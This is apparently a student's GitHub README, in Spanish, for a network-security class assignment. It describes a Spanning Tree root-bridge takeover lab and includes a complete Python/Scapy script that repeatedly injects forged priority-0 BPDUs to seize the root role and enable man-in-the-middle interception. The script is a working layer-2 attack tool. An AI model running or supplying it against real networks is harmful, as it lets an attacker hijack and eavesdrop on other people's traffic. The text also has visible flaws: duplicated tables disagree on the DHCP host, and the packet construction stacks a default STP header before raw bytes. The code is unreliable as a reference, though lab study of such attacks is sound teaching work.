# SegR_DHCP-STP-Claim-Root-Bridge-Attack-Simulaci-n-con-Scapy
Script en Python con Scapy que simula un STP Claim Root Bridge Attack, realizado como asignación de Seguridad de Redes con el profesor Jonathan Rondón :))

## STP Claim Root Bridge Attack Script
Con Scapy :)

### Descripción 

¡Hola! Soy Dayreni Elizabeth Feliz Castillo y este es mi proyecto para la materia de Seguridad de Redes.

Este script es una herramienta de pentesting educativa que desarrollé como parte de las actividades prácticas asignadas por mi maestro, Jonathan Rondón. El propósito de este código es demostrar, en un entorno controlado y autorizado, una vulnerabilidad crítica en el protocolo Spanning Tree Protocol (STP) conocida como STP Root Bridge Takeover.

El protocolo STP se utiliza en redes conmutadas para evitar bucles a nivel de capa 2. Funciona eligiendo un switch como "puente raíz" (Root Bridge) que actúa como el punto central de la topología. Este script utiliza la librería Scapy para inyectar paquetes BPDU (Bridge Protocol Data Units) falsos en la red, anunciando al atacante como el nuevo puente raíz con una prioridad más baja (y por tanto, superior) a la de cualquier otro switch.

##### ⚠️ Advertencia Importante: Este script debe utilizarse únicamente con fines educativos y en entornos de laboratorio donde se cuente con el permiso explícito del administrador de la red. Su uso en redes ajenas o sin autorización es ilegal y puede tener consecuencias graves.


Objetivo del Script
-------------
El objetivo principal de este script es realizar un ataque de STP Root Bridge Takeover para:

1. **Suplantar al puente raíz legítimo**: Forzar una reconvergencia de la red para que el dispositivo del atacante se convierta en el nuevo Root Bridge.

3. **Centralizar el tráfico de capa 2**: Al ser el Root Bridge, todo el tráfico de la red que deba atravesar enlaces redundantes pasará obligatoriamente a través del atacante.

5. **Facilitar ataques Man-in-the-Middle (MitM)**: Esta posición privilegiada permite al atacante escuchar, interceptar y modificar todo el tráfico de la red de forma transparente para los usuarios.

### Configuración de Red del Entorno de Pruebas
-------------
Todos los scripts de ataque fueron diseñados y probados en el siguiente entorno de laboratorio. Es crucial replicar esta configuración para que los ataques funcionen como se espera.
 
### Resumen Ejecutivo
| Parámetro | Valor |
|---|---|
| Topología | 5 dispositivos (1 Router, 2 Switches, 2 Hosts) |
| Red | 192.168.1.0/24 |
| VLAN | 1 (Default/Nativa) |
| Protocolo STP | PVST+ (Per-VLAN Spanning Tree) |
| Servicio DHCP | Habilitado en IOU1 |
| Pool DHCP | 192.168.1.10 - 192.168.1.253 |

### Dispositivos y Direccionamiento IP

| Parámetro | Valor |
|---|---|
| Topología | 5 dispositivos (1 Router, 2 Switches, 2 Hosts) |
| Red | 192.168.1.0/24 |
| VLAN | 1 (Default/Nativa) |
| Protocolo STP | PVST+ (Per-VLAN Spanning Tree) |
| Servicio DHCP | Habilitado en R1 |
| Pool DHCP | 192.168.1.10 - 192.168.1.253 |

#### Conectividad Clave
R1 (e0/0) <---> SW1 (e0/0)
SW1 (e0/1) <---> SW2 (e0/0)
SW1 (e0/2) <---> Víctima
SW1 (e0/3) <---> Atacante (Kali Linux)

### Requisitos Previos
- Python 3
- Scapy: sudo apt-get install python3-scapy
- Privilegios de superusuario (root)

### Configuración y Ejecución

#### Creación del Archivo
```sudo nano stp_root_claim.py```

#### Permisos de Ejecución
```sudo chmod +x stp_root_claim.py```

#### Ejecución del Script
Asegúrate de que la variable interface en el script (por defecto ```"eth1"```) coincida con tu interfaz de red del atacante.

```sudo ./stp_root_claim.py```

### Detener el ataque
Presiona 
```
ctrl+c
```

**Link del Video**: https://youtu.be/hd8ukWHTikE

**Autor**: Dayreni Elizabeth Feliz Castillo

**Asignatura**: Seguridad de Redes

**Docente**: Jonathan Rondón

### SCRIPT :)

    
    #!/usr/bin/python3
    from scapy.all import *
    import time
    
    interface = "eth1"
    bridge_priority = 0
    bridge_mac = get_if_hwaddr(interface)
    
    def mac_to_int(mac):
        """Convierte una MAC en formato 'aa:bb:cc:dd:ee:ff' a entero."""
        return int(mac.replace(':', ''), 16)
    
    def send_stp_root_attack():
        print("[+] Iniciando ataque STP Claim Root Bridge...")
    
        # Construir identificadores (prioridad 0 + MAC)
        root_id = (bridge_priority << 48) + mac_to_int(bridge_mac)
        bridge_id = root_id
    
        ether = Ether(dst="01:80:C2:00:00:00", src=bridge_mac)
        llc = LLC(dsap=0x42, ssap=0x42, ctrl=0x03)
     
        # Usamos la sobrecarga de capas para forzar los campos manualmente
        stp = STP() / Raw(load=b'\x00\x00' + struct.pack("!Q", root_id) + b'\x00\x00' + struct.pack("!Q", bridge_id) + b'\x80\x01' + b'\x00\x14\x02\x0f')
    
        pkt = ether / llc / stp
    
        try:
            while True:
                sendp(pkt, iface=interface, verbose=0)
                print("[+] BPDU Root enviado (Priority 0)")
                time.sleep(2)
        except KeyboardInterrupt:
            print("[+] Ataque detenido.")
    
    if __name__ == "__main__":
        send_stp_root_attack()
